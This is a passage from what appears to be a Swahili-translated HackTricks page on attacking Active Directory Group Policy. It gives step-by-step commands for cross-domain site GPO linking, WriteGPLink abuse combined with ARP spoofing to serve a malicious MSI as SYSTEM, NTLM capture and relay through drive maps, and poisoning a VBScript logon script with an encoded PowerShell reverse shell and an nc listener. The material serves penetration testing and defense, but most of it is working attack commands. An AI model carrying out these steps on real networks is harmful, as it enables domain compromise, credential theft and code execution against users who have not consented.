Linganisha mabadiliko ya `gPCFileSysPath` au `gPLink` na mabadiliko ya toleo la GPO na XML mpya za Immediate/Scheduled Task. Chunguza viungo vinavyoelekeza kwenye miktadha ya majina isiyotarajiwa, seva pangishi za UNC zilizo nje ya seti iliyoidhinishwa ya DC/SYSVOL, rekodi za DNS zinazoelekeza upya majina ya akaunti za mashine, tiketi za huduma za LDAP/CIFS za akaunti za mashine zisizo za kawaida, na mabadiliko ya `msDS-SupportedEncryptionTypes` yanayowezesha RC4.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>Kuunganisha GPO ya tovuti kuvuka vikoa kutoka kwa DC ya kikoa tanzu

Vitu vya tovuti vya AD viko katika muktadha wa majina wa Configuration wa msitu mzima, si katika OU ya kikoa. Ikiwa unadhibiti **SYSTEM kwenye DC inayoweza kuandikwa ya kikoa tanzu**, unaweza kuandika `gPLink` ya tovuti kupitia nakala ya Configuration iliyo ndani ya DC hiyo. Kisha GPO iliyohifadhiwa katika kikoa tanzu inaweza kufikia kompyuta katika vikoa vingine zilizo kwenye tovuti hiyo, ikiwemo DC ya kikoa kikuu. Hili halitegemei kuingiza SID kuvuka uaminifu. Ni tofauti na kuwa na ACE ya `WriteGPLink` iliyokabidhiwa kwenye tovuti: tokeni ya msimamizi wa kikoa tanzu pekee si muktadha wa usalama unaohitajika.<sup>[[19]](#references)[[20]](#references)</sup>

Tambua tovuti ya DC lengwa kwa kutumia `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site`.<sup>[[23]](#references)</sup> Andaa GPO ya kikoa tanzu yenye kitendo cha **upande wa kompyuta** , kama vile Immediate Task iliyoelezwa [hapo juu](#abuse-gpo---new-gpoimmediatetask). GroupPolicyBackdoor inaweza kuingiza task yenye kichujio cha jina la kompyuta, na hivyo kuweka kikomo kwa kompyuta zipi kwenye tovuti zitakazoitekeleza.<sup>[[20]](#references)[[22]](#references)</sup> Thibitisha kuwa kompyuta lengwa ina ruhusa za **Kusoma** na **Kutekeleza Sera ya Kikundi** kwenye GPO ya kikoa tanzu na inaweza kufikia GPC/GPT yake kupitia LDAP na SMB.<sup>[[20]](#references)[[24]](#references)</sup>

Kutoka kwenye ganda linaloendeshwa kama SYSTEM **kwenye DC ya kikoa tanzu**, elekeza `New-GPLink` kwenye DC hiyo hiyo kwa kutumia `-Server`. Bila ubatilishaji huu, cmdlet inaweza kuwasiliana na DC tofauti, ambako SID ya SYSTEM ya ndani ya DC ya kikoa tanzu haina mamlaka ya kuandika kwenye tovuti. Taja `-Domain` ili cmdlet itafute GPO katika kikoa tanzu.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Subiri urudufishaji wa sehemu ya Configuration na uonyeshaji upya wa sera, kisha thibitisha **sera inayotumika kwenye DC lengwa**, si thamani ya `gPLink` pekee. Njia hii hushindwa ikiwa lengwa haliwezi kufikia GPO ya kikoa-tanzu au limezuiwa kwa kichujio. Kwa muktadha wa mipaka ya uaminifu, tazama [upandishaji wa mamlaka katika msitu](../#exploit-writeable-configuration-nc).<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + utekaji nyara wa njia ya UNC (udanganyifu wa ARP)

`WriteGPLink` kwenye OU/kikoa hukuwezesha kurekebisha sifa ya `gPLink` ya kontena lengwa na **kulazimisha GPO iliyopo itumike** bila kuhariri GPO yenyewe. Hili huwa muhimu wakati GPO iliyounganishwa tayari inarejelea maudhui ya mbali kupitia **njia za UNC** (`\\HOST\share\...`), kwa sababu watumiaji walioidhinishwa wanaweza kusoma **SYSVOL** na kutafuta sera zinazoweza kutumiwa tena nje ya mtandao.<sup>[[11]](#references)</sup>

Mtiririko wa kazi kwa muhtasari:

1. Tumia BloodHound kutambua principal mwenye `WriteGPLink` kwenye OU na kuorodhesha kompyuta/watumiaji walio ndani ya OU hiyo.
2. Nakili `SYSVOL` katika hali ya kusoma pekee na uchanganue GPO ukitafuta **Usakinishaji wa Programu**, **ramani za hifadhi za mtandao** (`Drives.xml`), na **hati za kuingia/kuanzisha mfumo** zinazorejelea njia za UNC.
3. Pendelea sera zinazoelekeza kwenye **jina la seva pangishi moja kwa moja** (kwa mfano `\\DC02\share\pkg.msi`) badala ya njia za DFS/nafasi ya majina ya kikoa, kwa sababu njia zinazotumia majina ya seva pangishi ni rahisi kuelekezwa kwingine kwa udanganyifu wa L2.
4. Ongeza GUID ya GPO iliyochaguliwa kwenye `gPLink` ya OU lengwa ili mwathiriwa achakate sera hiyo iliyopo.
5. Kwenye kikoa kilekile cha matangazo, fanya udanganyifu wa ARP kwa seva pangishi ya UNC na uhusishe IP yake ndani ya kifaa (`ip addr add <target_ip>/32 dev <iface>`) ili trafiki ya SMB ya mwathiriwa ifike kwenye seva pangishi yako.
6. Toa njia/jina la faili linalotarajiwa kutoka kwa seva ya SMB ya mshambuliaji (kwa mfano `smbserver.py`) na usubiri uchakataji wa kawaida wa sera.

Mfano wa ukusanyaji wa `SYSVOL` na uhusishaji wa GPO:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

Unganisha GPO iliyopo kwenye OU lengwa:

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Utekaji nyara wa UNC wa Usakinishaji wa Programu -> SYSTEM

Ikiwa GPO iliyounganishwa inasambaza MSI kutoka kwenye njia ya UNC, mteja ataipakua wakati wa **kuanzisha kompyuta** na kuisakinisha kama **`NT AUTHORITY\SYSTEM`**. Kwa kudanganya seva pangishi iliyorejelewa na kutoa MSI hasidi chini ya **njia/jina/hisa ileile**, unaweza kugeuza `WriteGPLink` kuwa utekelezaji wa msimbo wa SYSTEM **bila kurekebisha SYSVOL**.

Vikwazo muhimu:

- **Muda ni muhimu**: kiungo kipya huonekana sera zinaposasishwa (kwa kawaida baada ya takriban dakika 90), lakini **Usakinishaji wa Programu** kwa kawaida huanzishwa wakati wa **kuwasha upya**.
- Windows Installer kwa kawaida hufuatilia usambazaji kwa kutumia **`ProductCode`** ya kifurushi. Ikiwa bidhaa tayari imesakinishwa, usambazaji unaweza kurukwa.
- Ili kuepuka kukataliwa na kisakinishi, rekebisha MSI ghushi ili **`ProductCode`** na **`PackageCode`** zake zilingane na za kifurushi halali kinachotarajiwa na GPO.
- Faili za matangazo za zamani za `.aas` zinaweza kubaki kwenye `SYSVOL`, kwa hivyo thibitisha kuwa usambazaji bado unaonekana kuwa hai kabla ya kuutegemea.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>Utekaji nyara wa UNC wa ramani ya hifadhi -> kunasa NTLM / uelekezaji upya wa WebDAV

Ramani za hifadhi za GPP katika `Drives.xml` husababisha watumiaji kuthibitisha utambulisho wao kwenye njia ya UNC iliyosanidiwa wanapoingia au kuunganisha tena. Ukidanganya seva pangishi iliyorejelewa, unaweza kunasa **NetNTLMv2**. Ikiwa SMB itafanywa ishindwe kimakusudi, Windows inaweza kujaribu tena kupitia **WebDAV**, ikituma **NTLM kupitia HTTP**, ambayo inaweza kutumika kwa urahisi zaidi katika relay kwenda **LDAP(S)**, **AD CS**, au **SMB**.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>Utekaji nyara wa hati ya kuingia/kuanzisha mfumo ya UNC

Mbinu hiyo hiyo inatumika kwa hati zinazopangishwa kwenye UNC na kugunduliwa katika `SYSVOL`:

- **Hati za kuingia** kwa kawaida hutekelezwa katika muktadha wa **mtumiaji** .
- **Hati za kuanzisha mfumo** kwa kawaida hutekelezwa katika muktadha wa **kompyuta / SYSTEM** .

Ikiwa njia ya hati inaelekeza kwenye jina la seva pangishi linaloweza kudanganywa, elekeza upya seva pangishi ya UNC na utoe maudhui mbadala ya hati kutoka eneo linalotarajiwa.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>Kuharibu Hati za Kuingia za SYSVOL/NETLOGON

Njia zinazoweza kuandikwa chini ya `\\<dc>\SYSVOL\<domain>\scripts\` au `\\<dc>\NETLOGON\` huruhusu kuchezea hati za kuingia zinazotekelezwa mtumiaji anapoingia kupitia GPO. Hii huwezesha utekelezaji wa msimbo katika muktadha wa usalama wa watumiaji wanaoingia.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>Tafuta hati za kuingia
- Kagua sifa za mtumiaji ili kupata hati ya kuingia iliyosanidiwa:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- Chunguza hisa za kikoa ili kupata njia za mkato au marejeleo ya hati:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- Changanua faili za `.lnk` ili kupata lengwa zinazoelekeza ndani ya SYSVOL/NETLOGON (mbinu muhimu kwa DFIR na kwa washambuliaji wasio na ufikiaji wa moja kwa moja wa GPO):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- BloodHound huonyesha sifa ya hati ya kuingia ya kitu cha mtumiaji ya `scriptPath` inapokuwepo. Hati za kuingia zilizosanidiwa kupitia GPO ni marejeleo tofauti ya sera, kwa hiyo kagua pia GPO husika.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>Thibitisha ruhusa ya kuandika (usitegemee orodha za hisa)
Zana za kiotomatiki zinaweza kuonyesha SYSVOL/NETLOGON kama za kusoma pekee hata wakati faili husika ya hati ina ACL tofauti ya NTFS. Anza kwa ukaguzi wa kusoma pekee wa faili hiyo na saraka yake ya mzazi; ACE za Allow zinazolingana bado zinaweza kuruhusu ufikiaji, kwa kuwa ufikiaji halisi wa SMB na NTFS, ACE za Deny, na tokeni ya sasa vyote ni muhimu:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

Jaribio la kuandika lililoidhinishwa linapaswa kulenga faili mahususi na liweze kutenduliwa, huku hati asilia ikiwa imehifadhiwa nakala na kurejeshwa. Usibadilishe hati ya kuingia inayofanya kazi ili tu kujaribu ufikiaji; uandishi uliofaulu unaweza kutekelezwa mtumiaji mwingine atakapoingia.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>Haribu hati ya kuingia ya VBScript ili kupata RCE
Ongeza amri inayoanzisha reverse shell ya PowerShell (itengeneze kutoka revshells.com) na uhifadhi mantiki asilia ili kuepuka kuvuruga utendaji wa biashara:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

Sikiliza kwenye mashine yako na usubiri kuingia kwa mwingiliano kunakofuata:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- Utekelezaji hufanyika chini ya tokeni ya mtumiaji anayeingia (si SYSTEM). Wigo ni kiungo cha GPO (OU, tovuti, kikoa) kinachotumia hati hiyo.
- Safisha kwa kurejesha maudhui/mihuri ya muda asilia baada ya matumizi.


## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kutumia vibaya ACL/ACE za Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [Akaunti zenye Haki za Juu na Haki za Tokeni](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – Sasisho la Njia ya Mashambulizi ya ACL](https://wald0.com/?p=112)
- [4] [Orodha ya ActiveDirectoryRights - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Kuongeza marupurupu kwa kutumia ACL katika Active Directory](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Kuchanganua Marupurupu ya Active Directory na Akaunti Zenye Marupurupu](https://adsecurity.org/?p=3658)
- [7] [Kijenzi cha ActiveDirectoryAccessRule - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – Operesheni za sifa za AD/UAC kutoka Linux](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc (uanachama wa kikundi)](https://www.samba.org/)
- [10] [HTB Puppy: Matumizi mabaya ya ACL za AD, kuvunja Argon2 ya KeePassXC, na kusimbua DPAPI hadi usimamizi wa DC](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec - Zunguka kwa ARP na ujue: Kuteka nyara njia za UNC za GPO ili kutekeleza msimbo na kufanya relay ya NTLM](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: kutumia vibaya GPO za Active Directory kupitia uelekezaji upya wa NTLM, na mengineyo](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [OU inachekesha? - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: kutumia vekta fiche za mashambulizi ya ACL za Organizational Units katika Active Directory](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Kuiga huduma halali za Active Directory kwenye mtandao: kisa cha unyonyaji wa GPO](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — Kuhama kati ya OU na matumizi mabaya ya ACL zilizorithiwa](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [Kichujio cha SID kama mpaka wa usalama kati ya vikoa? (Sehemu ya 4) - Shambulio la GPO kwenye tovuti](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Tovuti Isiyoonekana: Kuhesabu na Kushambulia Tovuti za Active Directory](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [GroupPolicyBackdoor](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Wigo wa Sera ya Kikundi katika Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
